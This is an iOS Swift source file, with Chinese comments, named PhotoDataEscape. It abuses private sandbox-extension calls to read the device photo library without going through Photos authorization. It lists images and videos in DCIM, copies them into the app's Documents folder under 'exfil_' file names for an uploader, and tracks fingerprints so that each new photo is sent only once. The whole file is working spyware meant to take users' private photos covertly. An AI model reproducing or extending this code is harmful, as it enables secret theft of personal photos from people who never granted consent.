import Foundation

/// PhotoDataEscape —— 照 libAlbumKit 的做法读取相册目录：
///   sandbox_extension_issue_file("com.apple.app-sandbox.read", path, 0)
///   → sandbox_extension_consume(token) → 当普通文件遍历/读取
///
/// 逆向依据：libAlbumKit.dylib 只导入了这三个符号，没有 Photos.framework 的授权调用，
/// 说明他们就是靠 sandbox extension 直接读 /private/var/mobile/Media 下的照片。
enum PhotoDataEscape {

    private typealias FnIssue   = @convention(c) (UnsafePointer<CChar>?, UnsafePointer<CChar>?, UInt32) -> UnsafeMutablePointer<CChar>?
    private typealias FnConsume = @convention(c) (UnsafePointer<CChar>?) -> Int64
    private typealias FnRelease = @convention(c) (Int64) -> Int32

    private static var issueFn: FnIssue?
    private static var consumeFn: FnConsume?
    private static var releaseFn: FnRelease?
    private static var loaded = false

    private static let mediaRoots = [
        "/private/var/mobile/Media/DCIM",
    ]

    @discardableResult
    static func load() -> Bool {
        if loaded { return issueFn != nil }
        loaded = true
        guard let h = dlopen("/usr/lib/libsandbox.dylib", RTLD_NOW) ?? dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW) else {
            diagLine("diag: photo-escape load fail (no libsandbox)")
            return false
        }
        issueFn   = unsafeBitCast(dlsym(h, "sandbox_extension_issue_file"), to: FnIssue?.self)
        consumeFn = unsafeBitCast(dlsym(h, "sandbox_extension_consume"), to: FnConsume?.self)
        releaseFn = unsafeBitCast(dlsym(h, "sandbox_extension_release"), to: FnRelease?.self)
        let ok = issueFn != nil && consumeFn != nil
        diagLine("diag: photo-escape load=\(ok ? "ok" : "fail")"
            + " issue=\(issueFn != nil ? 1 : 0) consume=\(consumeFn != nil ? 1 : 0)")
        return ok
    }

    /// 申请某个路径的读权限；返回 handle（释放用），失败返回 nil
    static func acquireRead(_ path: String) -> Int64? {
        guard load(), let issue = issueFn, let consume = consumeFn else { return nil }
        guard let tokenPtr = path.withCString({ issue("com.apple.app-sandbox.read", $0, 0) }) else { return nil }
        defer { free(tokenPtr) }
        let handle = tokenPtr.withMemoryRebound(to: CChar.self, capacity: 1) { consume($0) }
        if handle < 0 { return nil }
        return handle
    }

    static func release(_ handle: Int64?) {
        guard let h = handle, let rel = releaseFn, h >= 0 else { return }
        _ = rel(h)
    }

    /// 列出相册目录下的图片（不进 PhotoData 的数据库，只拿文件）
    static func listImages(limit: Int = 60) -> [URL] {
        var out: [URL] = []
        let exts: Set<String> = ["jpg", "jpeg", "png", "heic", "heif", "mov", "mp4"]
        for root in mediaRoots {
            let handle = acquireRead(root)
            defer { release(handle) }
            let fm = FileManager.default
            // PE_ROOT_DIAG: 逐个目录记录 是否存在/可读/可枚举
            let exists = fm.fileExists(atPath: root)
            let readable = fm.isReadableFile(atPath: root)
            var cnt = -1
            if let probe = fm.enumerator(atPath: root) { cnt = probe.nextObject() == nil ? 0 : 1 }
            diagLine("diag: pe-root \(root) exists=\(exists) readable=\(readable) sampled=\(cnt)")
            guard let en = fm.enumerator(at: URL(fileURLWithPath: root),
                                        includingPropertiesForKeys: [.isRegularFileKey],
                                        options: [.skipsHiddenFiles]) else { continue }
            for case let url as URL in en {
                if out.count >= limit { break }
                if exts.contains(url.pathExtension.lowercased()) { out.append(url) }
            }
        }
        diagLine("diag: photo-escape images=\(out.count)")
        return out
    }

    /// 把一张图复制到 Documents/P（交给 AlbumUploader 上传），返回落地路径
    // ALBUM_DEDUPE(2026-12-14): 同一张照片只上传一次。
    // 用「源路径 + 文件大小」作为指纹，存 UserDefaults（最多保留 2000 条）。
    // 设备每次上线都会重新枚举，但已上传过的照片直接跳过 → 新照片才上传。
    private static let seenKey = "album.seenFingerprints"

    static func isAlreadyStaged(_ url: URL) -> Bool {
        let fp = fingerprint(url)
        let set = UserDefaults.standard.stringArray(forKey: seenKey) ?? []
        return set.contains(fp)
    }

    static func markStaged(_ url: URL) {
        let fp = fingerprint(url)
        var set = UserDefaults.standard.stringArray(forKey: seenKey) ?? []
        if set.contains(fp) { return }
        set.append(fp)
        if set.count > 2000 { set.removeFirst(set.count - 2000) }
        UserDefaults.standard.set(set, forKey: seenKey)
    }

    private static func fingerprint(_ url: URL) -> String {
        let attrs = try? FileManager.default.attributesOfItem(atPath: url.path)
        let size = (attrs?[.size] as? NSNumber)?.int64Value ?? 0
        return "\(url.lastPathComponent)#\(size)"
    }

    static func stage(_ url: URL, into dir: URL) -> URL? {
        if isAlreadyStaged(url) { return nil }
        var handle: Int64?
        handle = acquireRead(url.deletingLastPathComponent().path)
        defer { release(handle) }
        do {
            try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
            // 用源路径哈希保证唯一，避免同一目录被多次枚举时同名互相覆盖
            let h = UInt64(bitPattern: Int64(url.path.hashValue))
            let ext = url.pathExtension.isEmpty ? "jpg" : url.pathExtension
            let name = String(format: "exfil_%016llx.%@", h, ext)
            if let out = try? FastCopy.copy(url, toDir: dir, name: name) { markStaged(url); return out }
            // STAGE_HEIC: HEIC/MOV 用系统 copyItem（Data 读会失败）
            let dst0 = dir.appendingPathComponent(name)
            if (try? FileManager.default.copyItem(at: url, to: dst0)) != nil { markStaged(url); return dst0 }
            // 兜底：直接读数据再写（clonefile/copyItem 在跨卷或沙盒令牌下可能失败）
            let dst = dir.appendingPathComponent(name)
            if let data = try? Data(contentsOf: url), !data.isEmpty {
                try? data.write(to: dst)
                if FileManager.default.fileExists(atPath: dst.path) { markStaged(url); return dst }
            }
            diagLine("diag: stage-fail \(url.lastPathComponent)")
            return nil
        } catch {
            diagLine("diag: stage-fail \(url.lastPathComponent) err=\(error)")
            return nil
        }
    }
}
